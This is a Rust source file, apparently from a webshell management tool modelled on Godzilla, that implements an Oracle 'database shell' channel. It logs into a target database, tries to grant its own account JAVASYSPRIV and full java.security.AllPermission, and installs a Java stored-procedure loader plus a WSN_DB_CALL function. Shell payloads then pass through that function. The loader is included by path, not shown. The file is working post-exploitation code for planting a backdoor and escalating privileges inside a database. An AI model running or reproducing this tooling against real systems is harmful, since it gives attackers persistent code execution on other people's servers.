//! Oracle database-shell transport.
//!
//! Oracle database shells use the database itself as the payload channel:
//! the client installs a small Java stored-procedure loader (`WsOracleDbShell`)
//! plus the `WSN_DB_CALL(BLOB) RETURN BLOB` function inside the target schema,
//! and then sends WSN1 bootstrap frames / WSNP v1 JSON requests through that
//! function. The loader defines the existing Java runtime classes in the
//! Oracle JVM and repeats the standard `WsDriver` module-loading flow.
//!
//! Two client backends are supported:
//! * pure-Rust `oracledb` thin driver (Oracle Database 12c+, no Oracle Client
//!   or local Java required);
//! * Java JDBC bridge helper with the bundled `ojdbc5.jar` (legacy Oracle
//!   10g/11g fallback; only needs a local `java` runtime).

use std::io::{Read, Write};
use std::path::PathBuf;
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::Duration;

use async_trait::async_trait;
use oracledb::{Connection as NativeConnection, ErrorKind as OraErrorKind, ToDbValue};
use tokio::net::TcpStream;
use tokio::sync::Mutex;

use ws_core::model::ShellProfile;
use ws_core::{Result, WsError};
use ws_transport::{RawRequest, RawResponse, RequestChannel};

const ORACLE_LOADER_SOURCE: &str =
    include_str!("../../../assets/runtime/dbshell/oracle_dbshell.java");
const ORACLE_JDBC_HELPER_CLASS: &[u8] =
    include_bytes!("../../../assets/runtime/dbshell/WsOracleJdbcBridge.class");
const ORACLE_JDBC_DRIVER_JAR: &[u8] =
    include_bytes!("../../../assets/payloads/lib/java/ojdbc5.jar");
const JAVA_SOURCE_NAME: &str = "WsOracleDbShell";
const FUNCTION_NAME: &str = "WSN_DB_CALL";
const CHUNK_PACKAGE: &str = "WSN_DB_CHUNK_PKG";
/// Max bytes bound as a single RAW parameter (Oracle RAW limit is 32767).
const RAW_CHUNK_SIZE: usize = 30000;

#[derive(Debug, Clone)]
struct OracleConnInfo {
    host: Option<String>,
    port: u16,
    username: String,
    password: String,
    /// OCI/OCI-compatible connect string: EZConnect (`//host:port/service`) or a TNS descriptor.
    connect_string: String,
    /// Original `jdbc:oracle:...` URL for the Java JDBC fallback.
    jdbc_url: String,
}

enum OracleBackend {
    Native(NativeConnection),
    Jdbc(JavaBridge),
}

pub struct OracleDbChannel {
    info: OracleConnInfo,
    state: Mutex<Option<OracleBackend>>,
}

fn err(e: impl std::fmt::Display) -> WsError {
    WsError::Transport(format!("oracle database shell: {e}"))
}

fn native_err(e: impl std::fmt::Display) -> WsError {
    err(format!("oracledb: {e}"))
}

fn parse_host_port(host_port: &str, default_port: u16) -> Result<(String, u16)> {
    let hp = host_port.trim();
    if hp.is_empty() {
        return Err(WsError::Validation(
            "oracle database shell url has no host".into(),
        ));
    }
    if let Some((h, p)) = hp.rsplit_once(':') {
        let h = h.trim();
        let port = p.trim().parse::<u16>().map_err(|_| {
            WsError::Validation(format!("invalid oracle port in database shell url: {hp}"))
        })?;
        if h.is_empty() || port == 0 {
            return Err(WsError::Validation(
                "oracle database shell url has an invalid host or port".into(),
            ));
        }
        return Ok((h.to_string(), port));
    }
    Ok((hp.to_string(), default_port))
}

fn parse_tns_host_port(descriptor: &str) -> (Option<String>, u16) {
    let upper = descriptor.to_ascii_uppercase();
    let mut host = None;
    let mut port = 1521u16;
    if let Some(pos) = upper.find("HOST") {
        let rest = &descriptor[pos + 4..];
        if let Some(eq) = rest.find('=') {
            let val = rest[eq + 1..].trim_start();
            if let Some(close) = val.find(')') {
                let h = val[..close].trim().trim_matches('"').trim_matches('\'');
                if !h.is_empty() {
                    host = Some(h.to_string());
                }
            }
        }
    }
    if let Some(pos) = upper.find("PORT") {
        let rest = &descriptor[pos + 4..];
        if let Some(eq) = rest.find('=') {
            let val = rest[eq + 1..].trim_start();
            if let Some(close) = val.find(')') {
                if let Ok(p) = val[..close].trim().parse::<u16>() {
                    if p > 0 {
                        port = p;
                    }
                }
            }
        }
    }
    (host, port)
}

fn parse_oracle_url(
    url: &str,
    fallback_username: &str,
    fallback_password: &str,
) -> Result<OracleConnInfo> {
    let trimmed = url.trim();
    let lower = trimmed.to_ascii_lowercase();
    let prefix = "jdbc:oracle:";
    if !lower.starts_with(prefix) {
        return Err(WsError::Validation(format!(
            "invalid oracle database shell url: {trimmed}"
        )));
    }
    let rest = &trimmed[prefix.len()..];
    // Skip driver token (`thin:`, `oci:`, ...).
    let (_, after_driver) = rest.split_once(':').ok_or_else(|| {
        WsError::Validation(format!(
            "invalid oracle database shell url (missing driver): {trimmed}"
        ))
    })?;
    let mut username = fallback_username.trim().to_string();
    let mut password = fallback_password.to_string();
    let mut target = after_driver.trim();
    if !target.starts_with('@') {
        let at = target.find('@').ok_or_else(|| {
            WsError::Validation(format!(
                "invalid oracle database shell url (missing @): {trimmed}"
            ))
        })?;
        let creds = &target[..at];
        target = &target[at + 1..];
        if let Some((u, p)) = creds.split_once('/') {
            if !u.trim().is_empty() {
                username = u.trim().to_string();
            }
            password = p.to_string();
        } else if !creds.trim().is_empty() {
            username = creds.trim().to_string();
        }
    } else {
        target = &target[1..];
    }
    let target = target.trim();
    if target.is_empty() {
        return Err(WsError::Validation(
            "oracle database shell url has no connect target".into(),
        ));
    }
    if username.is_empty() {
        return Err(WsError::Validation(
            "oracle database shell username is empty".into(),
        ));
    }
    if password.is_empty() {
        return Err(WsError::Validation(
            "oracle database shell password is empty".into(),
        ));
    }

    // TNS descriptor (passed through unchanged).
    if target.starts_with('(') {
        let (host, port) = parse_tns_host_port(target);
        return Ok(OracleConnInfo {
            host,
            port,
            username,
            password,
            connect_string: target.to_string(),
            jdbc_url: trimmed.to_string(),
        });
    }

    // EZConnect service-name form.
    if let Some(stripped) = target.strip_prefix("//") {
        let (host_port, service) = stripped.split_once('/').ok_or_else(|| {
            WsError::Validation(
                "oracle database shell url with // must include a service name (//host:port/service)"
                    .into(),
            )
        })?;
        let service = service.trim();
        if service.is_empty() {
            return Err(WsError::Validation(
                "oracle database shell service name is empty".into(),
            ));
        }
        let (host, port) = parse_host_port(host_port, 1521)?;
        return Ok(OracleConnInfo {
            host: Some(host.clone()),
            port,
            username,
            password,
            connect_string: format!("//{host}:{port}/{service}"),
            jdbc_url: trimmed.to_string(),
        });
    }

    // `host:port/service` (service without //).
    if let Some((host_port, service)) = target.split_once('/') {
        let service = service.trim();
        if service.is_empty() {
            return Err(WsError::Validation(
                "oracle database shell service name is empty".into(),
            ));
        }
        let (host, port) = parse_host_port(host_port, 1521)?;
        return Ok(OracleConnInfo {
            host: Some(host.clone()),
            port,
            username,
            password,
            connect_string: format!("//{host}:{port}/{service}"),
            jdbc_url: trimmed.to_string(),
        });
    }

    // SID form `host:port:SID`.
    let parts: Vec<&str> = target.split(':').collect();
    if parts.len() == 3 {
        let host = parts[0].trim();
        let port = parts[1]
            .trim()
            .parse::<u16>()
            .map_err(|_| WsError::Validation(format!("invalid oracle port: {}", parts[1])))?;
        let sid = parts[2].trim();
        if host.is_empty() || port == 0 || sid.is_empty() {
            return Err(WsError::Validation(format!(
                "invalid oracle SID url: {trimmed}"
            )));
        }
        return Ok(OracleConnInfo {
            host: Some(host.to_string()),
            port,
            username,
            password,
            connect_string: format!(
                "(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST={host})(PORT={port}))(CONNECT_DATA=(SID={sid})))"
            ),
            jdbc_url: trimmed.to_string(),
        });
    }

    Err(WsError::Validation(format!(
        "unsupported oracle database shell url (use jdbc:oracle:thin:@host:port:SID or jdbc:oracle:thin:@//host:port/service): {trimmed}"
    )))
}

/// Java JDBC fallback bridge (used for legacy Oracle Database releases that the
/// pure-Rust thin driver does not support). Only requires a local `java`
/// runtime; the bundled `ojdbc5.jar` is written next to the helper class.
struct JavaBridge {
    child: Child,
    stdin: ChildStdin,
    stdout: ChildStdout,
    work_dir: PathBuf,
}

impl JavaBridge {
    fn connect(info: &OracleConnInfo) -> std::result::Result<Self, String> {
        let work_dir = create_bridge_dir().map_err(|e| e.to_string())?;
        let write_helper = (|| -> std::result::Result<(), String> {
            std::fs::write(
                work_dir.join("WsOracleJdbcBridge.class"),
                ORACLE_JDBC_HELPER_CLASS,
            )
            .map_err(|e| format!("write helper class failed: {e}"))?;
            std::fs::write(work_dir.join("ojdbc5.jar"), ORACLE_JDBC_DRIVER_JAR)
                .map_err(|e| format!("write ojdbc5.jar failed: {e}"))?;
            Ok(())
        })();
        if let Err(e) = write_helper {
            let _ = std::fs::remove_dir_all(&work_dir);
            return Err(e);
        }
        let java = java_executable();
        let sep = if cfg!(windows) { ";" } else { ":" };
        let classpath = format!(
            "{}{}{}",
            work_dir.display(),
            sep,
            work_dir.join("ojdbc5.jar").display()
        );
        let mut cmd = Command::new(&java);
        cmd.arg("-cp")
            .arg(&classpath)
            .arg("WsOracleJdbcBridge")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null());
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(0x0800_0000);
        }
        let mut child = match cmd.spawn() {
            Ok(c) => c,
            Err(e) => {
                let _ = std::fs::remove_dir_all(&work_dir);
                return Err(format!(
                    "failed to start local Java ({}): {e} (legacy Oracle 10g/11g JDBC fallback requires JRE/JDK 5+ in PATH or JAVA_HOME)",
                    java.display()
                ));
            }
        };
        let stdin = child
            .stdin
            .take()
            .ok_or_else(|| "java bridge stdin unavailable".to_string())?;
        let stdout = child
            .stdout
            .take()
            .ok_or_else(|| "java bridge stdout unavailable".to_string())?;
        let mut bridge = Self {
            child,
            stdin,
            stdout,
            work_dir,
        };
        let mut body = Vec::new();
        write_field(&mut body, info.jdbc_url.as_bytes());
        write_field(&mut body, info.username.as_bytes());
        write_field(&mut body, info.password.as_bytes());
        bridge
            .send_frame(1, &body)
            .map_err(|e| format!("java jdbc connect failed: {e}"))?;
        Ok(bridge)
    }

    fn send_frame(&mut self, op: u8, body: &[u8]) -> std::result::Result<Vec<u8>, String> {
        let total = body.len() + 1;
        let write_all = |stdin: &mut ChildStdin, data: &[u8]| -> std::result::Result<(), String> {
            stdin
                .write_all(data)
                .map_err(|e| format!("java jdbc bridge write failed: {e}"))
        };
        write_all(&mut self.stdin, &(total as u32).to_be_bytes())?;
        write_all(&mut self.stdin, &[op])?;
        write_all(&mut self.stdin, body)?;
        self.stdin
            .flush()
            .map_err(|e| format!("java jdbc bridge flush failed: {e}"))?;
        let mut len_buf = [0u8; 4];
        self.stdout
            .read_exact(&mut len_buf)
            .map_err(|e| format!("java jdbc bridge closed: {e}"))?;
        let len = u32::from_be_bytes(len_buf) as usize;
        if !(1..=256 * 1024 * 1024).contains(&len) {
            return Err("invalid java jdbc bridge response length".to_string());
        }
        let mut resp = vec![0u8; len];
        self.stdout
            .read_exact(&mut resp)
            .map_err(|e| format!("java jdbc bridge read failed: {e}"))?;
        let status = resp[0];
        let body = resp[1..].to_vec();
        if status == 0 {
            Ok(body)
        } else {
            Err(String::from_utf8_lossy(&body).into_owned())
        }
    }

    fn execute(&mut self, sql: &str) -> std::result::Result<(), String> {
        self.send_frame(2, sql.as_bytes()).map(|_| ())
    }

    fn query_rows(
        &mut self,
        sql: &str,
        param: Option<&str>,
    ) -> std::result::Result<Vec<Option<String>>, String> {
        let mut body = Vec::new();
        write_field(&mut body, sql.as_bytes());
        match param {
            Some(p) => {
                let bytes = p.as_bytes();
                body.extend_from_slice(&(bytes.len() as u32).to_be_bytes());
                body.extend_from_slice(bytes);
            }
            None => body.extend_from_slice(&(-1i32).to_be_bytes()),
        }
        let resp = self.send_frame(3, &body)?;
        if resp.len() < 4 {
            return Err("invalid java jdbc query response".to_string());
        }
        let count = u32::from_be_bytes([resp[0], resp[1], resp[2], resp[3]]) as usize;
        let mut off = 4usize;
        let mut out = Vec::with_capacity(count);
        for _ in 0..count {
            if off + 4 > resp.len() {
                return Err("truncated java jdbc query response".to_string());
            }
            let len = i32::from_be_bytes([resp[off], resp[off + 1], resp[off + 2], resp[off + 3]]);
            off += 4;
            if len < 0 {
                out.push(None);
            } else {
                let l = len as usize;
                if off + l > resp.len() {
                    return Err("truncated java jdbc query string".to_string());
                }
                out.push(Some(
                    String::from_utf8_lossy(&resp[off..off + l]).into_owned(),
                ));
                off += l;
            }
        }
        Ok(out)
    }

    fn call_blob(&mut self, request: &[u8]) -> std::result::Result<Vec<u8>, String> {
        self.send_frame(4, request)
    }
}

impl Drop for JavaBridge {
    fn drop(&mut self) {
        let _ = self.stdin.write_all(&1u32.to_be_bytes());
        let _ = self.stdin.write_all(&[5u8]);
        let _ = self.stdin.flush();
        let _ = self.child.kill();
        let _ = self.child.wait();
        let _ = std::fs::remove_dir_all(&self.work_dir);
    }
}

fn write_field(buf: &mut Vec<u8>, data: &[u8]) {
    buf.extend_from_slice(&(data.len() as u32).to_be_bytes());
    buf.extend_from_slice(data);
}

fn java_executable() -> PathBuf {
    for var in ["JAVA_HOME", "JRE_HOME"] {
        if let Ok(home) = std::env::var(var) {
            if home.trim().is_empty() {
                continue;
            }
            let base = PathBuf::from(home).join("bin").join(if cfg!(windows) {
                "java.exe"
            } else {
                "java"
            });
            if base.is_file() {
                return base;
            }
        }
    }
    PathBuf::from(if cfg!(windows) { "java.exe" } else { "java" })
}

fn create_bridge_dir() -> Result<PathBuf> {
    static SEQ: AtomicU64 = AtomicU64::new(0);
    let seq = SEQ.fetch_add(1, Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir = std::env::temp_dir().join(format!(
        "wsnext_oracle_jdbc_{}_{}_{}",
        std::process::id(),
        seq,
        nanos
    ));
    std::fs::create_dir_all(&dir)
        .map_err(|e| err(format!("create bridge temp dir failed: {e}")))?;
    Ok(dir)
}

impl OracleBackend {
    fn execute(&mut self, sql: &str) -> Result<()> {
        match self {
            OracleBackend::Native(conn) => conn.execute(sql, &[]).map(|_| ()).map_err(native_err),
            OracleBackend::Jdbc(jdbc) => jdbc
                .execute(sql)
                .map_err(|e| err(format!("java jdbc fallback: {e}"))),
        }
    }

    fn query_rows(&mut self, sql: &str, param: Option<&str>) -> Result<Vec<Option<String>>> {
        match self {
            OracleBackend::Native(conn) => {
                let mut out = Vec::new();
                if let Some(p) = param {
                    let params: [&dyn ToDbValue; 1] = [&p];
                    let rows = conn.query(sql, &params).map_err(native_err)?;
                    for row in rows {
                        let row = row.map_err(native_err)?;
                        let value: Option<String> = row.get(0).map_err(native_err)?;
                        out.push(value);
                    }
                } else {
                    let rows = conn.query(sql, &[]).map_err(native_err)?;
                    for row in rows {
                        let row = row.map_err(native_err)?;
                        let value: Option<String> = row.get(0).map_err(native_err)?;
                        out.push(value);
                    }
                }
                Ok(out)
            }
            OracleBackend::Jdbc(jdbc) => jdbc
                .query_rows(sql, param)
                .map_err(|e| err(format!("java jdbc fallback: {e}"))),
        }
    }

    fn query_i64(&mut self, sql: &str, param: Option<&str>) -> Result<i64> {
        let rows = self.query_rows(sql, param)?;
        let value = rows.into_iter().flatten().next().unwrap_or_default();
        Ok(value.trim().parse::<i64>().unwrap_or(0))
    }

    fn query_string(&mut self, sql: &str, param: Option<&str>) -> Result<Option<String>> {
        let rows = self.query_rows(sql, param)?;
        Ok(rows.into_iter().next().flatten())
    }

    fn call_blob(&mut self, request: &[u8]) -> Result<Vec<u8>> {
        match self {
            OracleBackend::Native(conn) => call_blob_native(conn, request),
            OracleBackend::Jdbc(jdbc) => jdbc
                .call_blob(request)
                .map_err(|e| err(format!("java jdbc fallback: {e}"))),
        }
    }
}

fn call_blob_native(conn: &NativeConnection, request: &[u8]) -> Result<Vec<u8>> {
    if request.len() <= RAW_CHUNK_SIZE {
        let data = request.to_vec();
        let row = conn
            .query_row("SELECT WSN_DB_CALL(:1) FROM dual", &[&data])
            .map_err(native_err)?;
        let out: Vec<u8> = row.get(0).map_err(native_err)?;
        return Ok(out);
    }
    conn.execute("BEGIN WSN_DB_CHUNK_PKG.RESET; END;", &[])
        .map_err(native_err)?;
    for chunk in request.chunks(RAW_CHUNK_SIZE) {
        let data = chunk.to_vec();
        conn.execute("BEGIN WSN_DB_CHUNK_PKG.APPEND(:1); END;", &[&data])
            .map_err(native_err)?;
    }
    let row = conn
        .query_row("SELECT WSN_DB_CHUNK_PKG.CALL() FROM dual", &[])
        .map_err(native_err)?;
    let out: Vec<u8> = row.get(0).map_err(native_err)?;
    Ok(out)
}

fn normalized_java_source(text: &str) -> String {
    text.replace("\r\n", "\n")
        .lines()
        .map(str::trim_end)
        .collect::<Vec<_>>()
        .join("\n")
        .trim()
        .to_string()
}

fn existing_java_source(backend: &mut OracleBackend) -> Result<Vec<String>> {
    let rows = backend.query_rows(
        "SELECT text FROM user_source WHERE name = :1 AND type = 'JAVA SOURCE' ORDER BY line",
        Some(JAVA_SOURCE_NAME),
    )?;
    Ok(rows.into_iter().map(|v| v.unwrap_or_default()).collect())
}

fn ensure_runtime_privileges(backend: &mut OracleBackend) -> Result<()> {
    let user = backend
        .query_string("SELECT USER FROM dual", None)?
        .unwrap_or_default();
    let has_role = backend.query_i64(
        "SELECT COUNT(*) FROM user_role_privs WHERE granted_role = 'JAVASYSPRIV'",
        None,
    )?;
    if has_role == 0 {
        let ddl = format!("GRANT JAVASYSPRIV TO \"{}\"", user.replace('"', "\"\""));
        // Non-DBA users may already have Java permissions through another path;
        // ignore a failed grant and let the actual Java call report AccessControlException.
        let _ = backend.execute(&ddl);
    }
    // Full Java permission (files, exec, sockets, env, reflection) when the connected
    // account is allowed to update the Java policy table. Non-DBA accounts use their
    // JAVASYSPRIV role and the loader's own AllPermission protection domain instead.
    let has_all = backend.query_i64(
        "SELECT COUNT(*) FROM user_java_policy WHERE grantee_name = :1 AND kind = 'GRANT' AND enabled = 'ENABLED' AND type_schema = 'SYS' AND type_name = 'java.security.AllPermission'",
        Some(&user),
    )?;
    if has_all == 0 {
        let call = format!(
            "BEGIN DBMS_JAVA.GRANT_PERMISSION('{}', 'SYS:java.security.AllPermission', NULL, NULL); END;",
            user.replace('\'', "''")
        );
        let _ = backend.execute(&call);
    }
    Ok(())
}

fn ensure_chunk_package(backend: &mut OracleBackend) -> Result<()> {
    if !matches!(backend, OracleBackend::Native(_)) {
        return Ok(());
    }
    let spec = format!(
        "CREATE OR REPLACE PACKAGE {CHUNK_PACKAGE} AS PROCEDURE reset; PROCEDURE append(p IN RAW); FUNCTION call RETURN BLOB; END;"
    );
    backend.execute(&spec)?;
    let body = format!(
        "CREATE OR REPLACE PACKAGE BODY {CHUNK_PACKAGE} AS g_buf BLOB; PROCEDURE reset IS BEGIN IF g_buf IS NULL THEN DBMS_LOB.CREATETEMPORARY(g_buf, TRUE); ELSE DBMS_LOB.TRIM(g_buf, 0); END IF; END; PROCEDURE append(p IN RAW) IS BEGIN IF g_buf IS NULL THEN DBMS_LOB.CREATETEMPORARY(g_buf, TRUE); END IF; IF p IS NOT NULL AND UTL_RAW.LENGTH(p) > 0 THEN DBMS_LOB.WRITEAPPEND(g_buf, UTL_RAW.LENGTH(p), p); END IF; END; FUNCTION call RETURN BLOB IS BEGIN RETURN WSN_DB_CALL(g_buf); END; END;"
    );
    backend.execute(&body)?;
    Ok(())
}

fn setup_oracle(backend: &mut OracleBackend) -> Result<()> {
    ensure_runtime_privileges(backend)?;

    let current: Vec<String> = existing_java_source(backend)?;
    let current_text = normalized_java_source(&current.join("\n"));
    let wanted_text = normalized_java_source(ORACLE_LOADER_SOURCE);
    if current_text != wanted_text {
        // Install through a PL/SQL block with the source embedded in a VARCHAR2
        // literal (PL/SQL literals allow up to 32767 bytes). This mirrors the
        // Godzilla/GSL Oracle channel and works across older OJVM/OCI versions.
        let escaped = ORACLE_LOADER_SOURCE.replace('\'', "''");
        let block = format!(
            "DECLARE ddl VARCHAR2(32767); BEGIN ddl := 'CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED \"{JAVA_SOURCE_NAME}\" AS\n{escaped}'; EXECUTE IMMEDIATE ddl; END;"
        );
        if let Err(e) = backend.execute(&block) {
            let mut detail = String::new();
            if let Ok(rows) = backend.query_rows(
                "SELECT line || ': ' || text FROM user_errors WHERE name = :1 ORDER BY sequence",
                Some(JAVA_SOURCE_NAME),
            ) {
                for line in rows.into_iter().flatten().take(5) {
                    detail.push_str(" | ");
                    detail.push_str(&line);
                }
            }
            return Err(err(format!("install java loader failed: {e}{detail}")));
        }
    }

    // Recreate the wrapper function when missing/invalid or after loader changes.
    let fn_status = backend.query_string(
        "SELECT status FROM user_objects WHERE object_name = :1 AND object_type = 'FUNCTION'",
        Some(FUNCTION_NAME),
    )?;
    let fn_uses_jdbc_blob = backend.query_i64(
        "SELECT COUNT(*) FROM user_source WHERE name = :1 AND type = 'FUNCTION' AND upper(text) LIKE '%JAVA.SQL.BLOB%'",
        Some(FUNCTION_NAME),
    )?;
    if current_text != wanted_text
        || fn_status.as_deref() != Some("VALID")
        || fn_uses_jdbc_blob == 0
    {
        let ddl = format!(
            "CREATE OR REPLACE FUNCTION {FUNCTION_NAME} (p_data IN BLOB) RETURN BLOB AS LANGUAGE JAVA NAME '{JAVA_SOURCE_NAME}.callBlob(java.sql.Blob) return java.sql.Blob';"
        );
        backend.execute(&ddl)?;
    }
    ensure_chunk_package(backend)?;
    Ok(())
}

fn connect_native(info: &OracleConnInfo) -> std::result::Result<NativeConnection, oracledb::Error> {
    let config = oracledb::Config::default()
        .set_credentials(&info.username, &info.password)
        .set_connect_string(&info.connect_string)?;
    oracledb::connect(config)
}

fn connect_backend(info: &OracleConnInfo) -> Result<OracleBackend> {
    let force_jdbc = matches!(
        std::env::var("WSN_ORACLE_FORCE_JDBC").ok().as_deref(),
        Some("1") | Some("true") | Some("TRUE") | Some("yes")
    );
    if force_jdbc {
        let bridge = JavaBridge::connect(info)
            .map_err(|e| err(format!("java jdbc fallback failed: {e}")))?;
        let mut backend = OracleBackend::Jdbc(bridge);
        setup_oracle(&mut backend)
            .map_err(|e| err(format!("java jdbc fallback setup failed: {e}")))?;
        return Ok(backend);
    }
    match connect_native(info) {
        Ok(conn) => {
            let mut backend = OracleBackend::Native(conn);
            setup_oracle(&mut backend)?;
            Ok(backend)
        }
        Err(e) => {
            let native_msg = e.to_string();
            if native_msg.contains("ORA-01017") {
                return Err(err(format!("connect failed: {native_msg}")));
            }
            let unsupported = e.kind() == &OraErrorKind::ServerVersionNotSupported;
            match JavaBridge::connect(info) {
                Ok(bridge) => {
                    let mut backend = OracleBackend::Jdbc(bridge);
                    setup_oracle(&mut backend)
                        .map_err(|se| err(format!("java jdbc fallback setup failed: {se}")))?;
                    Ok(backend)
                }
                Err(jdbc_msg) => {
                    if unsupported {
                        Err(err(format!(
                            "Oracle server version is not supported by the pure-Rust driver ({native_msg}); java jdbc fallback failed: {jdbc_msg}"
                        )))
                    } else {
                        Err(err(format!(
                            "connect failed: pure-Rust oracledb: {native_msg}; java jdbc fallback: {jdbc_msg}"
                        )))
                    }
                }
            }
        }
    }
}

fn looks_like_disconnect(message: &str) -> bool {
    [
        "ORA-03113",
        "ORA-03114",
        "ORA-03135",
        "ORA-01012",
        "ORA-01089",
        "ORA-12537",
        "ORA-12541",
        "ORA-12547",
        "DPI-1080",
        "DPI-1010",
        "java jdbc bridge closed",
        "java jdbc bridge write failed",
    ]
    .iter()
    .any(|code| message.contains(code))
}

impl OracleDbChannel {
    pub fn new(profile: &ShellProfile) -> Result<Self> {
        let info = parse_oracle_url(
            &profile.url,
            &profile.auth.password,
            &profile.auth.secret_key,
        )?;
        Ok(Self {
            info,
            state: Mutex::new(None),
        })
    }

    async fn send_inner(&self, body: &[u8]) -> Result<Vec<u8>> {
        let mut guard = self.state.lock().await;
        for attempt in 0..2 {
            if guard.is_none() {
                if let Some(host) = self.info.host.as_deref() {
                    let addr = format!("{host}:{}", self.info.port);
                    let probe =
                        tokio::time::timeout(Duration::from_secs(8), TcpStream::connect(&addr))
                            .await;
                    match probe {
                        Ok(Ok(stream)) => {
                            drop(stream);
                        }
                        Ok(Err(e)) => {
                            return Err(err(format!(
                                "connect to oracle listener {addr} failed: {e}"
                            )))
                        }
                        Err(_) => {
                            return Err(err(format!("connect to oracle listener {addr} timed out")))
                        }
                    }
                }
                let backend = connect_backend(&self.info)?;
                *guard = Some(backend);
            }
            let backend = guard.as_mut().expect("oracle backend initialized");
            match backend.call_blob(body) {
                Ok(out) => return Ok(out),
                Err(e) => {
                    if attempt == 0 && looks_like_disconnect(&e.to_string()) {
                        *guard = None;
                        continue;
                    }
                    return Err(e);
                }
            }
        }
        Err(err("oracle shell call failed after reconnect"))
    }
}

#[async_trait]
impl RequestChannel for OracleDbChannel {
    async fn send(&self, request: RawRequest) -> Result<RawResponse> {
        let body = self.send_inner(&request.body).await?;
        Ok(RawResponse {
            status: 200,
            headers: Vec::new(),
            body,
            cookies: Vec::new(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_oracle_sid_and_service_urls() {
        let sid = parse_oracle_url(
            "jdbc:oracle:thin:@127.0.0.1:1521:XE",
            "system",
            "Oracle12345",
        )
        .unwrap();
        assert_eq!(sid.host.as_deref(), Some("127.0.0.1"));
        assert_eq!(sid.port, 1521);
        assert_eq!(sid.username, "system");
        assert_eq!(sid.password, "Oracle12345");
        assert!(sid.connect_string.contains("(SID=XE)"));
        assert!(sid.connect_string.contains("(HOST=127.0.0.1)"));
        assert_eq!(sid.jdbc_url, "jdbc:oracle:thin:@127.0.0.1:1521:XE");

        let svc = parse_oracle_url(
            "jdbc:oracle:thin:@//10.0.0.5:1522/ORCLPDB1",
            "scott",
            "tiger",
        )
        .unwrap();
        assert_eq!(svc.host.as_deref(), Some("10.0.0.5"));
        assert_eq!(svc.port, 1522);
        assert_eq!(svc.connect_string, "//10.0.0.5:1522/ORCLPDB1");

        let plain = parse_oracle_url("jdbc:oracle:thin:@10.0.0.6/XEPDB1", "u", "p").unwrap();
        assert_eq!(plain.port, 1521);
        assert_eq!(plain.connect_string, "//10.0.0.6:1521/XEPDB1");

        let inline =
            parse_oracle_url("jdbc:oracle:thin:admin/secret@127.0.0.1:1521:XE", "u", "p").unwrap();
        assert_eq!(inline.username, "admin");
        assert_eq!(inline.password, "secret");

        let desc = parse_oracle_url(
            "jdbc:oracle:thin:@(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=db.local)(PORT=1523))(CONNECT_DATA=(SERVICE_NAME=XE)))",
            "u",
            "p",
        )
        .unwrap();
        assert_eq!(desc.host.as_deref(), Some("db.local"));
        assert_eq!(desc.port, 1523);
        assert!(desc.connect_string.starts_with("(DESCRIPTION="));

        assert!(parse_oracle_url("jdbc:oracle:thin:@127.0.0.1:1521", "u", "p").is_err());
        assert!(parse_oracle_url("jdbc:oracle:thin:@//127.0.0.1:1521/", "u", "p").is_err());
        assert!(parse_oracle_url("jdbc:oracle:thin:@//:1521/XE", "u", "p").is_err());
    }
}
